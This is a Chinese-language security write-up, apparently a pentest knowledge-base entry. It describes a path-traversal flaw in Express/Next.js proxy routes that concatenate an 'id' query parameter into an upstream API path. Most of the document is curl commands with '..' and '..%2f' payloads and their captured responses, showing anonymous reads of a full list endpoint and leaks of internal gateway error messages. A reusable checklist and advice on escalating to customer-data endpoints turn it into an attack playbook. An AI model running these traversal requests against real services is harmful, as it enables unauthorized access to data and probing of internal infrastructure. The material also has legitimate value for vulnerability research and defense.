# Express 代理 query 参数拼进上游 URI 路径 → `..` 路由归一化 / 上游网关错误泄露

> 通用化记录（目标主机以 `<TARGET_HOST>` 表示）。适用面：Next.js + Express 前端站自建的
> 内部聚合代理，其路由形如 `GET /api/<业务词>?id=<val>`，服务端把 `<val>` **当作路径段**
> 拼成上游 `http://<upstream>/api/<业务词>/<val>` 后再转发。

## 0. 前置与环境
- 目标 HTTPS 可达；零账号 / 零 Cookie / 零 Authorization。
- 指纹：响应头 `X-Powered-By: Express`，HTML 内 `__NEXT_DATA__`；候选路由 `/api/beneficio`、
  `/api/sucursales`、`/api/cajeros`、`/api/zonas`、`/api/forms` 等业务词。
- 本机有 fake-ip / 企业代理：必须 `curl --noproxy '*'`。
- **必须 `--path-as-is`**：否则 curl 客户端自行消解 `../`，直接测不出。
- 节奏 ≥2.6s/请求、单线程、只发 GET。

## 1. 基线：先证明 `id` 是被当路径段而不是查表主键

```bash
curl -sS --noproxy '*' --path-as-is -i \
  'https://<TARGET_HOST>/api/beneficio?id=1'
```

实测：

```
HTTP/1.1 200
Content-Length: 53
{"codigo":"NOK","descripcion":"Datos no encontrados"}
```

控制组 `id=zzq` → 同样 53B、同 sha（`74539b75`）。两条完全同构，说明服务端没有对 `id`
做语义校验，而是把它塞进了 URL 路径。

## 2. 一步命中：`..` 把上游路径归一化成列表端点

```bash
curl -sS --noproxy '*' --path-as-is \
  'https://<TARGET_HOST>/api/beneficio?id=1/..' -o out.json -w '%{size_download} %{http_code}\n'
```

实测：

```
200 326133
{"codigo":"OK","descripcion":"Se ejecutó el servicio correctamente",
 "beneficios":[{"dias":[...],"cuotas":["12"],"rubro":"Automotor","logo":"https://..."} , ... ]}
```

共 582 条记录、326,133 字节。

**判据（三维同时满足才算成立）**
1. 体积 53B → 数十万字节；
2. `codigo` 由 `NOK` 变 `OK`（业务成功码）；
3. 顶层出现列表键（`beneficios`）。

三者同时成立即证明拼接后的 `/api/beneficio/1/..` 在上游被归一化为 `/api/beneficios`，
以列表语义执行。

## 3. 可重复性：同 sha 复现

```bash
curl -sS --noproxy '*' --path-as-is 'https://<TARGET_HOST>/api/beneficio?id=../beneficios'
curl -sS --noproxy '*' --path-as-is 'https://<TARGET_HOST>/api/beneficio?id=..%2fbeneficios'
```

实测：两者均 200 / 326133B，sha 与第 2 步一致（`3f067e7e`）。
→ 编码变体同样生效，说明不是字面 `..` 的字符串匹配问题，而是服务端解码后拼接、
交由上游做路径归一化。

## 4. 越界穿透：到达上游 API 网关并泄露其校验模型

```bash
curl -sS --noproxy '*' --path-as-is 'https://<TARGET_HOST>/api/beneficio?id=../'
```

实测：

```
HTTP/1.1 200 (97B)
{"httpCode":"404","httpMessage":"Not Found",
 "moreInformation":"No resources match requested URI"}
```

`id=../<不存在的服务>/<随机串>`（如 `../wch/zzqkv7x2`、`../turnos_online/zzqinvalid`）
返回同一 97B 文案。

带 query 的兄弟端点：

```bash
curl -sS --noproxy '*' --path-as-is \
  'https://<TARGET_HOST>/api/beneficios?rubro=..%2f..%2f<随机串>'
```

实测：

```
HTTP/1.1 200 (109B)
{"httpCode":"400","httpMessage":"Bad Request",
 "moreInformation":"Request did not match allowed-feature list"}
```

**判据**：`No resources match requested URI` / `did not match allowed-feature list`
是**上游 API 网关的专有错误模型**（不是前端 Express 的 Node 异常，也不是 nginx 错误页）。
它的出现证明参数已穿过 Express 代理进入内部网关，且网关对 URI 做资源匹配、对 feature
做白名单校验 —— 这是内部路由结构与鉴权模型的直接泄露，可作为后续横向的指纹。
（对照：直接 `GET /api/beneficios` 只回 224B 的
`Error: Unexpected token u in JSON at position 0`，是前端 Node 解析异常，层级明显不同。）

## 5. 阴性边界（做过对照，别重复耗包）

- `/api/wch` 反代（第三方 CMS）：3 级 `../` 被前置 nginx 400（~150B）拦，1–2 级只到 CDN
  且 403。那是另一条链（前缀反代未归一化 → 上游 authoring），见 kb 条目
  `express-prefix-proxy-dotdot-upstream-authoring-route-leak`；不要与本条混为一谈。
- 同站 `forms` / `sucursales` / `cajeros` / `centros` / `zonas` 做同样 `..` 穿越无响应差异
  （已逐一对照）。
- 直接打列表端点 `/api/beneficios` 失败 → **穿越是匿名取到全量目录的唯一路径**，这正是本条的价值。
- 写方法未测/未开：该路由只消费 query，不要用 POST 结果判死。

## 6. 影响与定级

- 已证：匿名读取上游列表端点全量数据（582 条）；上游 API 网关的错误模型 / 路由命名 /
  feature 白名单语义外泄。
- 未证：未取得业务凭据、未越权写入、无跨租户。
- 本例数据为公开营销目录（rubro / cuotas / logo），无 PII → **定 low**。
- 升级路径：同类目标若上游换成客户数据端点（预约、账户、合同），同一手法可直接升到
  high。拿到一个这样的入口后，把该 proxy 前缀下的兄弟业务词逐个用 `id=1/..` 试一遍。

## 7. 复用 checklist

1. 指纹 Express + `__NEXT_DATA__`，枚举 `/api/<业务词>` 自建代理路由。
2. 用合法 `id` 打基线，记下体积/状态码/业务码。
3. `--path-as-is` 打 `id=1/..`，看是否跳到列表端点（体积暴涨 + codigo OK + 顶层列表键）。
4. 换 `id=../beneficios`、`id=..%2fbeneficios` 验可重复（比 sha）。
5. 打 `id=../` 与 `?rubro=..%2f..%2f<随机>`，抓上游网关专有错误文案，确认穿透层级。
6. 记录三项：泄露数据是否有 PII、是否有写能力、上游是否还有更强的兄弟端点 —— 决定定级。